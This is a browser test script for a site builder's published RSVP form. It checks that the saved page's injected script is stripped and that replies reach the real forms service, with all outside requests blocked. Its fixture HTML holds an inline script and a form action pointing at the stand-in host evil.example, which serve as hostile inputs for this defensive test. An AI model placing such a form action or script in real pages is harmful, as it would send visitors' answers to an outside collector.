// Real Chromium check of a working form (docs/V0.6-forms.md): the built public
// page under the real site headers, the real forms service, and a stand-in for
// Turnstile. Synthetic data only; nothing leaves this machine.
//   node scripts/browser-site-forms.mjs [screenshot directory]
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { DatabaseSync } from "node:sqlite";
import { chromium } from "playwright-core";
import { publishable } from "../src/badge.mjs";
import { handleForm } from "../src/forms-worker.mjs";
import { createPageBuilder } from "../src/public-page.mjs";
import { applyToProjection, SCHEMA_PROJECTION } from "../src/publication.mjs";
import { FORMS_ORIGIN, FORMS_SITE_CSP, SITES_ORIGIN } from "../src/site-csp.mjs";
import { PUBLIC_HEADERS } from "../src/sites-worker.mjs";
import { d1Adapter } from "../src/workspace/publication.mjs";
import { d1 } from "../tests/fixtures/static-cloud.mjs";

const shots = process.argv[2];
const read = (path) => readFileSync(new URL("../" + path, import.meta.url), "utf8");
const saved = `<!doctype html><html lang="en"><head><title>Ana and Tom</title><style>
body{margin:0;font:17px/1.6 Georgia,serif;color:#2f3b35;background:#faf7f1}main{max-width:560px;margin:auto;padding:40px 24px}
form{display:grid;gap:16px}input:not([type=radio]),select,textarea{display:block;box-sizing:border-box;width:100%;padding:12px;font:inherit}
fieldset{border:1px solid #cbd3c4}button{padding:14px;background:#405b55;color:#fff;border:0;font:inherit}</style></head><body><main>
<h1>Ana and Tom</h1><script>document.title="script ran"</script><form action="https://evil.example/collect">
<label>Your name <input name="name" required></label><label>Email <input type="email" name="email"></label>
<fieldset><legend>Will you come?</legend><label><input type="radio" name="attend" value="yes" required> Yes</label>
<label><input type="radio" name="attend" value="no"> No</label></fieldset>
<label>Meal <select name="meal"><option value="">Choose one</option><option>Fish</option><option>Vegetarian</option></select></label>
<label>Message <textarea name="message"></textarea></label><button>Send RSVP</button></form></main></body></html>`;

const sites = new DatabaseSync(":memory:");
sites.exec(SCHEMA_PROJECTION + read("public-sites-migrations/0002_public_forms.sql"));
const replies = new DatabaseSync(":memory:");
replies.exec(read("form-replies-migrations/0001_form_replies.sql"));
const page = await createPageBuilder({
  planOf: async () => "free",
  badge: publishable,
  forms: true,
})(saved, { owner: "a", projectId: "p-1", form: { contact: "ana@example.com" } });
await applyToProjection(
  d1Adapter(d1(sites)),
  { site_id: "ana-and-tom", epoch: 1, kind: "publish", revision_id: "r1" },
  page,
);
const allow = { limit: async () => ({ success: true }) };
const env = {
  SITE_FORMS: "on",
  PUBLIC_SITES: d1(sites),
  FORM_REPLIES: d1(replies),
  VISITOR_LIMIT: allow,
  FORM_LIMIT: allow,
  TURNSTILE_SECRET_KEY: "secret",
  TURNSTILE_SITE_KEY: "sitekey",
};
// Stands in for Turnstile: passes at once, and carries the widget's own data.
const widget = `(function run(){if(document.readyState==="loading")return addEventListener("DOMContentLoaded",run);const w=document.querySelector(".cf-turnstile"),i=document.createElement("input");
i.type="hidden";i.name="cf-turnstile-response";i.value=w.dataset.action+"."+w.dataset.cdata;w.append(i);if(!window.hold)window[w.dataset.callback]()})()`;
const verify = async (_url, init) => {
  const [action, cdata] = JSON.parse(init.body).response.split(".");
  return Response.json({
    success: true,
    hostname: new URL(FORMS_ORIGIN).hostname,
    action,
    cdata,
    challenge_ts: new Date().toISOString(),
  });
};

const browser = await chromium.launch({
  executablePath: process.env.CHROME_BIN ?? "google-chrome",
  // Speculative connections skip interception, so names never resolve either.
  args: ["--no-proxy-server", "--host-resolver-rules=MAP * ~NOTFOUND"],
});
try {
  for (const width of [390, 1280]) {
    replies.exec("DELETE FROM form_replies");
    const context = await browser.newContext({
      viewport: { width, height: 900 },
      deviceScaleFactor: shots ? 2 : 1,
    });
    const tab = await context.newPage();
    const posted = [];
    const outside = [];
    const errors = [];
    let hold = Boolean(shots);
    tab.on("pageerror", (e) => errors.push(String(e)));
    await context.route("**/*", async (route) => {
      const request = route.request();
      const url = new URL(request.url());
      if (url.href === SITES_ORIGIN + "/ana-and-tom/")
        return route.fulfill({
          contentType: "text/html; charset=utf-8",
          headers: { ...PUBLIC_HEADERS, "Content-Security-Policy": FORMS_SITE_CSP },
          body: page,
        });
      if (url.origin === FORMS_ORIGIN) {
        const res = await handleForm(
          new Request(url, {
            method: request.method(),
            headers: await request.allHeaders(),
            body: request.postData() ?? undefined,
          }),
          env,
          { fetch: verify },
        );
        const body = await res.text();
        if (request.method() === "POST") posted.push(body);
        return route.fulfill({
          status: res.status,
          headers: Object.fromEntries(res.headers),
          body,
        });
      }
      if (url.href === "https://challenges.cloudflare.com/turnstile/v0/api.js")
        return route.fulfill({
          contentType: "text/javascript",
          body: (hold ? "window.hold=true;" : "") + widget,
        });
      outside.push(url.href);
      return route.abort();
    });
    const shot = (name) =>
      shots && tab.screenshot({ path: `${shots}/${name}-${width}.png`, fullPage: true });

    await tab.goto(SITES_ORIGIN + "/ana-and-tom/");
    assert.equal(await tab.title(), "Ana and Tom", "the page runs no script");
    const trap = await tab.locator("form > div[aria-hidden=true]").boundingBox();
    assert.ok(trap.width <= 1 && trap.height <= 1, "the trap field isn't shown");
    await shot("form");
    // The browser itself asks for a missing answer before anything is sent.
    await tab.getByRole("button", { name: "Send RSVP" }).click();
    assert.equal(tab.url(), SITES_ORIGIN + "/ana-and-tom/");
    await tab.getByLabel("Your name").fill('Zoë "Z" <Lee>');
    await tab.getByLabel("Yes").check();
    await tab.getByLabel("Meal").selectOption("Vegetarian");
    await tab.getByLabel("Message").fill("Line one\nLine two");
    const checked = tab.waitForResponse((r) => r.request().method() === "POST");
    await tab.getByRole("button", { name: "Send RSVP" }).click();
    await checked;
    // Read what the server sent, not the browser's copy: the check page can submit
    // itself and navigate away first, which discards the browser's response body.
    assert.ok(posted[0], "the check page was served");
    assert.doesNotMatch(posted[0], /Zoë|Vegetarian|Line one/, "sealed");
    if (hold) {
      await tab.getByRole("heading", { name: "One quick check" }).waitFor();
      await shot("check");
      hold = false;
      await tab.evaluate("lwSend()");
    }
    await tab.getByRole("heading", { name: "Thank you" }).waitFor();
    await shot("thanks");
    const rows = replies.prepare("SELECT answers FROM form_replies").all();
    assert.equal(rows.length, 1);
    assert.deepEqual(JSON.parse(rows[0].answers), [
      ["Your name", 'Zoë "Z" <Lee>'],
      ["Email", ""],
      ["Will you come?", "Yes"],
      ["Meal", "Vegetarian"],
      ["Message", "Line one\nLine two"],
    ]);
    await tab.getByRole("link", { name: "Back to the website" }).click();
    await tab.waitForURL(SITES_ORIGIN + "/ana-and-tom/");
    await tab.getByText("contact ana@example.com").waitFor();
    await tab.getByRole("link", { name: "Form privacy" }).click();
    await tab.getByRole("heading", { name: "Form privacy" }).waitFor();
    await shot("privacy");
    assert.deepEqual([outside, errors], [[], []]);
    await context.close();
  }
  console.log(
    "PASS: a published form reaches the replies database through the check, at 390 and 1280 px",
  );
} finally {
  await browser.close();
}
